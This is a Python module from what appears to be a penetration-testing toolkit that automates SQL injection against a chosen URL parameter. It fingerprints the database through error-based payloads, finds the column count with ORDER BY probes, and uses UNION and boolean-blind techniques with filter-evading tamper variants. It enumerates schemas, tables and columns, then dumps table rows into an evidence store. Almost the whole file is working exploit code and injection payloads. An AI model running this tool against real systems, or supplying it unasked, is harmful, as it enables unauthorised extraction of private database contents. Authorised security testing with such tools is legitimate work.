from __future__ import annotations

import re
import time
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import httpx

from .evidence import ATTRIBUTION, EvidenceStore
from .tamper import tamper_chain

MARK_L = "qpxzq"
MARK_R = "qzvzq"

DBMS_PATTERNS = [
    (r"(?i)mysql|mariadb", "mysql"),
    (r"(?i)postgresql|pg_", "postgresql"),
    (r"(?i)microsoft sql|sql server|odbc sql server", "mssql"),
    (r"(?i)sqlite|SQLITE_ERROR", "sqlite"),
    (r"(?i)ora-\d{5}", "oracle"),
]


@dataclass
class WireResult:
    status: int
    text: str
    elapsed_ms: float
    payload: str
    technique: str


@dataclass
class BeustqReport:
    dbms: str = ""
    databases: list[str] = field(default_factory=list)
    tables: dict[str, list[str]] = field(default_factory=dict)
    columns: dict[str, dict[str, list[str]]] = field(default_factory=dict)
    rows: dict[str, list[str]] = field(default_factory=dict)
    techniques_used: list[str] = field(default_factory=list)
    dumpable: bool = False
    notes: list[str] = field(default_factory=list)


def _inject_get(url: str, param: str, payload: str) -> str:
    p = urlparse(url)
    qs = parse_qs(p.query, keep_blank_values=True) or {param: [""]}
    qs[param] = [payload]
    return urlunparse(p._replace(query=urlencode(qs, doseq=True)))


def fire(
    client: httpx.Client,
    url: str,
    param: str,
    payload: str,
    *,
    method: str,
    data: dict | None,
    headers: dict,
    json_body: dict | None,
    technique: str,
) -> WireResult:
    t0 = time.perf_counter()
    if json_body is not None:
        body = dict(json_body)
        body[param] = payload
        r = client.post(url, json=body, headers={**headers, "Content-Type": "application/json"})
    elif method.upper() == "POST" and data is not None:
        r = client.post(url, data={**data, param: payload}, headers=headers)
    else:
        r = client.get(_inject_get(url, param, payload), headers=headers)
    ms = (time.perf_counter() - t0) * 1000
    return WireResult(r.status_code, r.text, ms, payload, technique)


def fingerprint_dbms(text: str) -> str:
    low = text.lower()
    for pat, name in DBMS_PATTERNS:
        if re.search(pat, text) or pat.lower() in low:
            return name
    if "syntax" in low and "sql" in low:
        return "unknown-sql"
    return ""


def marker_extract(text: str) -> list[str]:
    return re.findall(re.escape(MARK_L) + r"(.+?)" + re.escape(MARK_R), text, re.DOTALL)


def union_column_count(
    client: httpx.Client, url: str, param: str, **kw: Any
) -> int:
    for n in range(1, 9):
        cols = ",".join(str(i) for i in range(1, n + 1))
        pl = f"' ORDER BY {n}-- "
        res = fire(client, url, param, pl, technique="U-order", **kw)
        if res.status == 200 and "error" not in res.text.lower()[:500]:
            continue
        if n > 1:
            return n - 1
    return 3


def try_union(
    client: httpx.Client,
    url: str,
    param: str,
    inner_sql: str,
    col_count: int,
    **kw: Any,
) -> WireResult | None:
    sel = f"CONCAT('{MARK_L}',({inner_sql}),'{MARK_R}')"
    fields = ["NULL"] * col_count
    fields[0] = sel
    if col_count > 1:
        fields[1] = sel
    union = f"' UNION ALL SELECT {','.join(fields)}-- "
    for pl in tamper_chain(union):
        res = fire(client, url, param, pl, technique="U", **kw)
        if marker_extract(res.text):
            return res
    return None


def boolean_is_true(
    client: httpx.Client,
    url: str,
    param: str,
    condition_sql: str,
    base_len: int,
    **kw: Any,
) -> bool:
    pl = f"' AND ({condition_sql})-- "
    res = fire(client, url, param, pl, technique="B", **kw)
    if abs(len(res.text) - base_len) > 12:
        return True
    pl2 = f"' AND NOT ({condition_sql})-- "
    res2 = fire(client, url, param, pl2, technique="B", **kw)
    return abs(len(res2.text) - base_len) > 12 and len(res.text) != len(res2.text)


def bisect_char(
    client: httpx.Client,
    url: str,
    param: str,
    expr: str,
    index: int,
    base_len: int,
    **kw: Any,
) -> str:
    lo, hi = 32, 126
    sub = f"ASCII(SUBSTRING(({expr}),{index},1))"
    while lo < hi:
        mid = (lo + hi) // 2
        cond = f"{sub}>{mid}"
        if boolean_is_true(client, url, param, cond, base_len, **kw):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo) if lo >= 32 else ""


def extract_string_blind(
    client: httpx.Client,
    url: str,
    param: str,
    expr: str,
    max_len: int,
    base_len: int,
    **kw: Any,
) -> str:
    out = []
    for i in range(1, max_len + 1):
        ch = bisect_char(client, url, param, expr, i, base_len, **kw)
        if not ch:
            break
        out.append(ch)
    return "".join(out)


def run_beustq_pipeline(
    url: str,
    *,
    param: str,
    method: str = "GET",
    data: dict[str, str] | None = None,
    headers: dict[str, str] | None = None,
    json_template: dict[str, Any] | None = None,
    proxy: str | None = None,
    timeout: float = 30.0,
    store: EvidenceStore | None = None,
    dbms_hint: str = "",
) -> BeustqReport:
    headers = headers or {"User-Agent": f"Tophat-BEUSTQ ({ATTRIBUTION})"}
    report = BeustqReport()
    kw = dict(method=method, data=data, headers=headers, json_body=json_template)

    with httpx.Client(verify=False, timeout=timeout, proxy=proxy) as client:
        base = fire(client, url, param, "test", technique="baseline", **kw)
        base_len = len(base.text)

        err_pl = "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION(),0x7e))-- "
        err_res = fire(client, url, param, err_pl, technique="E", **kw)
        report.dbms = dbms_hint or fingerprint_dbms(err_res.text) or fingerprint_dbms(base.text)

        if report.dbms.startswith("mysql") or report.dbms == "unknown-sql":
            cols = union_column_count(client, url, param, **kw)
            inner = "SELECT schema_name FROM information_schema.schemata LIMIT 5"
            u = try_union(client, url, param, inner, cols, **kw)
            if u:
                report.techniques_used.append("U")
                dbs = marker_extract(u.text)
                report.databases.extend(dbs)
                report.dumpable = bool(dbs)
                report.notes.append(f"union in-band: {len(dbs)} schemas")

        if not report.databases:
            name = extract_string_blind(
                client, url, param, "SELECT database()", 32, base_len, **kw
            )
            if name:
                report.techniques_used.append("B")
                report.databases.append(name)
                report.dumpable = True
                report.notes.append("boolean blind: current db")

        if report.dbms.startswith("mysql") and report.databases:
            db = report.databases[0].replace("'", "")
            cols = union_column_count(client, url, param, **kw)
            inner = f"SELECT table_name FROM information_schema.tables WHERE table_schema='{db}' LIMIT 10"
            u = try_union(client, url, param, inner, cols, **kw)
            if u:
                report.tables[db] = marker_extract(u.text)
                report.techniques_used.append("U-tables")

        for db, tbls in report.tables.items():
            report.columns[db] = {}
            for tbl in tbls[:3]:
                cols = union_column_count(client, url, param, **kw)
                inner = (
                    f"SELECT column_name FROM information_schema.columns "
                    f"WHERE table_schema='{db}' AND table_name='{tbl}' LIMIT 12"
                )
                u = try_union(client, url, param, inner, cols, **kw)
                if u:
                    report.columns[db][tbl] = marker_extract(u.text)
                    col_list = report.columns[db][tbl][:6]
                    if col_list:
                        csel = ",".join(f"IFNULL(`{c}`,'')" for c in col_list)
                        inner2 = f"SELECT GROUP_CONCAT(CONCAT_WS('|',{csel})) FROM `{tbl}` LIMIT 3"
                        u2 = try_union(client, url, param, inner2, cols, **kw)
                        if u2:
                            rows = marker_extract(u2.text)
                            report.rows[tbl] = rows
                            report.dumpable = True
                            report.techniques_used.append("U-dump")

    if store:
        import json

        store.record_extract("BEUSTQ_report.json", json.dumps(report.__dict__, indent=2))
        store.record_extract("BEUSTQ_databases.txt", "\n".join(report.databases))
        for db, tbls in report.tables.items():
            store.record_extract(f"BEUSTQ_tables_{db}.txt", "\n".join(tbls))
        store.record_extract("BEUSTQ_dumpable.txt", "DUMPABLE=yes\n" if report.dumpable else "DUMPABLE=no\n")

    return report